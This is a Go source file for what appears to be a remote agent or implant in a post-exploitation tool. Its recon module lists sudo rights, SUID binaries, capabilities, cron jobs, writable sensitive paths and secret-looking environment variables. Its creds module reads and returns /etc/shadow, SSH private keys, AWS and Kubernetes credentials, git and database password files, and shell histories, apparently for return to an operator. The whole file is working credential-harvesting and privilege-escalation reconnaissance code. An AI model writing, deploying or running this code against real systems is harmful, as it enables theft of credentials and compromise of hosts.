package agent

import (
	"fmt"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"syscall"
	"time"

	"github.com/mrofcodyx/lowtide/internal/proto"
)

var scanRoots = []string{"/bin", "/sbin", "/usr/bin", "/usr/sbin", "/usr/local/bin", "/usr/local/sbin", "/opt", "/snap/bin"}

func idName(id uint32) string {
	if u, err := user.LookupId(fmt.Sprintf("%d", id)); err == nil {
		return u.Username
	}
	return fmt.Sprintf("%d", id)
}

func fileOwner(fi os.FileInfo) (string, string) {
	st, ok := fi.Sys().(*syscall.Stat_t)
	if !ok {
		return "?", "?"
	}
	return idName(st.Uid), idName(st.Gid)
}

func scanSUIDAndCaps() (suid []string, caps []string) {
	seen := map[string]bool{}
	for _, root := range scanRoots {
		filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
			if err != nil {
				return nil
			}
			if d.IsDir() {
				if strings.Count(p, "/") > strings.Count(root, "/")+3 {
					return filepath.SkipDir
				}
				return nil
			}
			if seen[p] {
				return nil
			}
			seen[p] = true
			info, err := d.Info()
			if err != nil || !info.Mode().IsRegular() {
				return nil
			}
			if info.Mode()&os.ModeSetuid != 0 || info.Mode()&os.ModeSetgid != 0 {
				u, g := fileOwner(info)
				suid = append(suid, fmt.Sprintf("%s %s:%s %s", lsMode(info.Mode()), u, g, p))
			}
			buf := make([]byte, 64)
			if n, err := syscall.Getxattr(p, "security.capability", buf); err == nil && n > 0 {
				caps = append(caps, p)
			}
			return nil
		})
	}
	sort.Strings(suid)
	sort.Strings(caps)
	return
}

func writable(path string) bool {
	return syscall.Access(path, 2) == nil
}

var secretKeyRe = regexp.MustCompile(`(?i)(pass(word|wd)?|secret|token|api[_-]?key|access[_-]?key|credential|auth|aws_|private[_-]?key)`)

func envSecrets() []string {
	var out []string
	for _, kv := range os.Environ() {
		i := strings.IndexByte(kv, '=')
		if i <= 0 {
			continue
		}
		k, v := kv[:i], kv[i+1:]
		if v == "" || strings.HasPrefix(k, "LS_COLORS") {
			continue
		}
		if secretKeyRe.MatchString(k) {
			if len(v) > 160 {
				v = v[:160] + "..."
			}
			out = append(out, k+"="+v)
		}
	}
	sort.Strings(out)
	return out
}

func listCron() []string {
	var out []string
	for _, base := range []string{"/etc/cron.d", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly"} {
		entries, err := os.ReadDir(base)
		if err != nil {
			continue
		}
		for _, e := range entries {
			p := filepath.Join(base, e.Name())
			fi, err := e.Info()
			if err != nil {
				continue
			}
			flag := ""
			if fi.Mode().Perm()&0o002 != 0 {
				flag = " [world-writable]"
			}
			out = append(out, fmt.Sprintf("%s %s%s", fi.Mode().String(), p, flag))
		}
	}
	for _, p := range []string{"/etc/crontab", "/var/spool/cron/crontabs/root"} {
		if fi, err := os.Stat(p); err == nil {
			out = append(out, fmt.Sprintf("%s %s", fi.Mode().String(), p))
		}
	}
	if co, err := exec.Command("crontab", "-l").Output(); err == nil {
		lines := strings.Split(strings.TrimSpace(string(co)), "\n")
		out = append(out, fmt.Sprintf("crontab -l: %d line(s)", len(lines)))
	}
	return out
}

func (a *Agent) modRecon() *proto.Result {
	var b strings.Builder
	fmt.Fprintf(&b, "== identity\nuid=%d euid=%d gid=%d\n", os.Getuid(), os.Geteuid(), os.Getgid())
	if out, err := runCmd(3*time.Second, "sudo", "-n", "-l"); err != nil {
		fmt.Fprintf(&b, "sudo -n -l: %v\n", err)
	} else {
		fmt.Fprintf(&b, "sudo -n -l:\n%s\n", out)
	}
	sys, _, rel, _, mach := unameInfo()
	fmt.Fprintf(&b, "\n== kernel\n%s %s %s\n", sys, rel, mach)

	suid, caps := scanSUIDAndCaps()
	fmt.Fprintf(&b, "\n== suid/sgid (%d)\n%s\n", len(suid), strings.Join(suid, "\n"))
	if len(caps) > 0 {
		fmt.Fprintf(&b, "\n== file capabilities (%d)\n%s\n", len(caps), strings.Join(caps, "\n"))
	}

	fmt.Fprintf(&b, "\n== cron\n%s\n", strings.Join(listCron(), "\n"))

	fmt.Fprintf(&b, "\n== writable paths\n")
	for _, p := range []string{"/etc/passwd", "/etc/shadow", "/etc/sudoers", "/etc/crontab", "/etc/cron.d", "/etc/systemd/system", "/usr/local/bin", "/home", "/var/run/docker.sock", "/run/docker.sock"} {
		if _, err := os.Lstat(p); err != nil {
			continue
		}
		state := "no"
		if writable(p) {
			state = "YES"
		}
		fmt.Fprintf(&b, "%-28s writable=%s\n", p, state)
	}

	home, _ := os.UserHomeDir()
	fmt.Fprintf(&b, "\n== ssh\n")
	if entries, err := os.ReadDir(filepath.Join(home, ".ssh")); err == nil {
		for _, e := range entries {
			p := filepath.Join(home, ".ssh", e.Name())
			if fi, err := e.Info(); err == nil {
				fmt.Fprintf(&b, "%s %s\n", fi.Mode().String(), p)
			}
		}
	} else {
		fmt.Fprintf(&b, "no ~/.ssh (%v)\n", err)
	}

	fmt.Fprintf(&b, "\n== env secrets\n")
	sec := envSecrets()
	if len(sec) == 0 {
		fmt.Fprintf(&b, "(none among %d variables)\n", len(os.Environ()))
	} else {
		fmt.Fprintf(&b, "%s\n", strings.Join(sec, "\n"))
	}
	return &proto.Result{OK: true, Stdout: b.String()}
}

func (a *Agent) modCreds() *proto.Result {
	var b strings.Builder
	home, _ := os.UserHomeDir()
	b.WriteString("== env secrets\n")
	sec := envSecrets()
	if len(sec) == 0 {
		b.WriteString("(none)\n")
	} else {
		b.WriteString(strings.Join(sec, "\n") + "\n")
	}
	files := []string{
		"/etc/shadow", "/etc/gshadow",
		filepath.Join(home, ".ssh/id_rsa"), filepath.Join(home, ".ssh/id_ed25519"), filepath.Join(home, ".ssh/id_ecdsa"),
		filepath.Join(home, ".ssh/authorized_keys"), filepath.Join(home, ".ssh/known_hosts"), filepath.Join(home, ".ssh/config"),
		filepath.Join(home, ".aws/credentials"), filepath.Join(home, ".aws/config"),
		filepath.Join(home, ".netrc"), filepath.Join(home, ".git-credentials"), filepath.Join(home, ".pgpass"),
		filepath.Join(home, ".my.cnf"), filepath.Join(home, ".docker/config.json"), filepath.Join(home, ".kube/config"),
		filepath.Join(home, ".bash_history"), filepath.Join(home, ".zsh_history"), filepath.Join(home, ".python_history"),
		filepath.Join(home, ".viminfo"), filepath.Join(home, ".wget-hsts"),
	}
	const capTotal = 256 << 10
	for _, p := range files {
		fi, err := os.Stat(p)
		if err != nil || fi.IsDir() {
			continue
		}
		fmt.Fprintf(&b, "\n== %s (%d bytes, %s)\n", p, fi.Size(), fi.Mode().String())
		if b.Len() > capTotal {
			b.WriteString("(output cap reached)\n")
			break
		}
		f, err := os.Open(p)
		if err != nil {
			fmt.Fprintf(&b, "(unreadable: %v)\n", err)
			continue
		}
		buf := make([]byte, 8192)
		n, _ := f.Read(buf)
		f.Close()
		if n == 0 {
			b.WriteString("(empty)\n")
			continue
		}
		s := string(buf[:n])
		if n == len(buf) && fi.Size() > int64(n) {
			s += "\n... (truncated)\n"
		}
		b.WriteString(s)
		if !strings.HasSuffix(s, "\n") {
			b.WriteByte('\n')
		}
	}
	return &proto.Result{OK: true, Stdout: b.String()}
}
